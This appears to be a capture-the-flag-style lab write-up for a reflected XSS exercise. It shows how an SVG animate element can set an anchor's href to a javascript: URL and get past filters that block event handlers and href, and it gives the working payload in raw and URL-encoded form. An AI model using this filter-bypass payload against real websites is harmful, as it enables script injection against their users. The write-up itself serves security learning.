## Lab Information

- **Type:** Reflected XSS
    
- **Context:** HTML / SVG
    
- **Functionality:** Search
    
- **Protection:** Some HTML tags are whitelisted
    
- **Blocked:** Event handlers and anchor `href`
    
- **Goal:** Inject a vector that executes `alert()` when the simulated user clicks **Click**
    

---

## 1. Lab Description

The application contains a **Reflected XSS** vulnerability.

The filter allows some HTML tags but blocks:

- JavaScript event handlers such as `onclick`, `onload`, etc.
    
- The `href` attribute of anchor elements.
    

The lab user is simulated to click any injected vector containing the word:

```text
Click
```

The goal is therefore to create a clickable XSS vector without relying on:

```html
onclick=
```

or:

```html
href=
```

---

## 2. Initial Testing

I first tested a normal XSS payload through the website/comment functionality.

The application reflected values into attributes such as:

```html
href="http:example.com&quot;javascript:alert(1)"
```

I observed that the application performs escaping:

```text
"  →  &quot;
\  →  \\
```

For example:

```text
Input:
http:example.com\javascript:alert(1)

Output:
href="http:example.com\\javascript:alert(1)"
```

This prevents a simple attribute breakout.

---

## 3. Move to the Search Functionality

Because this is a **Reflected XSS** lab, I tested the search functionality.

I used Burp Intruder to enumerate HTML tags and discovered that:

```text
<a>   → 200 OK
<svg> → 200 OK
```

This showed that some tags were whitelisted.

However:

```html
<a href="javascript:alert(1)">Click</a>
```

was not useful because the `href` attribute is blocked.

Likewise, using:

```html
<svg onload=alert(1)>
```

does not work because event handlers are blocked.

---

# 4. Understanding the Bypass

At this point, the important restrictions were:

```text
href        → blocked
onclick     → blocked
onload      → blocked
other on*   → blocked
```

But:

```text
<svg>       → allowed
<a>         → allowed
```

Instead of assigning JavaScript directly to `href`, I used an SVG animation element to modify the `href` value dynamically.

The important element is:

```html
<animate>
```

The animation can manipulate an attribute using:

```html
attributeName
```

and provide a value using:

```html
values
```

This allows us to avoid directly writing:

```html
href="javascript:..."
```

---

## 5. Successful Payload

The working payload was:

```html
<svg><a><animate attributeName="href" values="javascript:alert(1)" /><text x="20" y="20">Click</text></a></svg>
```

### Payload breakdown

```html
<svg>
```

Creates the SVG context.

```html
<a>
```

Creates the clickable SVG link element without directly specifying `href`.

```html
<animate
    attributeName="href"
    values="javascript:alert(1)"
/>
```

The animation dynamically sets the `href` attribute to:

```javascript
javascript:alert(1)
```

The important point is that the payload does **not** directly contain:

```html
href="javascript:alert(1)"
```

Instead, SVG animation modifies the attribute.

Finally:

```html
<text x="20" y="20">Click</text>
```

creates visible text:

```text
Click
```

This is important because the PortSwigger simulated user clicks the injected vector.

---

## 6. Final Payload

### HTML

```html
<svg><a><animate attributeName="href" values="javascript:alert(1)" /><text x="20" y="20">Click</text></a></svg>
```

### URL-encoded

```text
%3Csvg%3E%3Ca%3E%3Canimate%20attributeName%3D%22href%22%20values%3D%22javascript%3Aalert%281%29%22%20%2F%3E%3Ctext%20x%3D%2220%22%20y%3D%2220%22%3EClick%3C%2Ftext%3E%3C%2Fa%3E%3C%2Fsvg%3E
```

---

# 7. Attack Flow

```text
Search parameter
      ↓
Input reflected into HTML
      ↓
Common XSS vectors blocked
      ↓
href blocked
      ↓
Event handlers blocked
      ↓
Enumerate allowed tags
      ↓
<svg> allowed
<a> allowed
      ↓
Use SVG <animate>
      ↓
Manipulate href dynamically
      ↓
href = javascript:alert(1)
      ↓
Display "Click"
      ↓
Simulated user clicks
      ↓
alert(1)
```

---

# 8. Why the Payload Works

The filter expects dangerous JavaScript to appear directly in an attribute such as:

```html
<a href="javascript:alert(1)">
```

and blocks it.

The payload uses a different mechanism:

```html
<animate attributeName="href" values="javascript:alert(1)">
```

The JavaScript URL is supplied as an **animation value**, which causes the SVG element to update its `href` dynamically.

Therefore the attack bypasses the direct `href` restriction.

---

# 9. Important Lessons

### 1. Don't assume `href` blocking means links are safe

The application may block:

```html
href="javascript:..."
```

while another mechanism can still modify the attribute.

### 2. Event-handler filtering is not enough

Blocking:

```html
onclick=
onload=
onerror=
```

doesn't necessarily prevent XSS if another browser feature can trigger JavaScript.

### 3. SVG is an important XSS attack surface

SVG has its own elements and behaviors that can interact with HTML attributes.

When normal HTML payloads are filtered, investigate:

```text
SVG elements
SVG attributes
SVG animation
SVG links
```

### 4. Think in terms of browser behavior

Instead of asking:

> "How can I bypass the `href` filter?"

Ask:

> "What other browser feature can cause this attribute to obtain a JavaScript URL?"

That shift led to the `<animate>` solution.

---

## Final Solution

```html
<svg><a><animate attributeName="href" values="javascript:alert(1)" /><text x="20" y="20">Click</text></a></svg>
```

### Core concept

```text
Blocked:
<a href="javascript:alert(1)">

Bypass:
<animate attributeName="href" values="javascript:alert(1)">
```

**Key takeaway:** When `href` and event handlers are blocked, investigate alternative browser/SVG mechanisms that can dynamically modify a clickable element instead of trying to break out of the blocked attribute directly.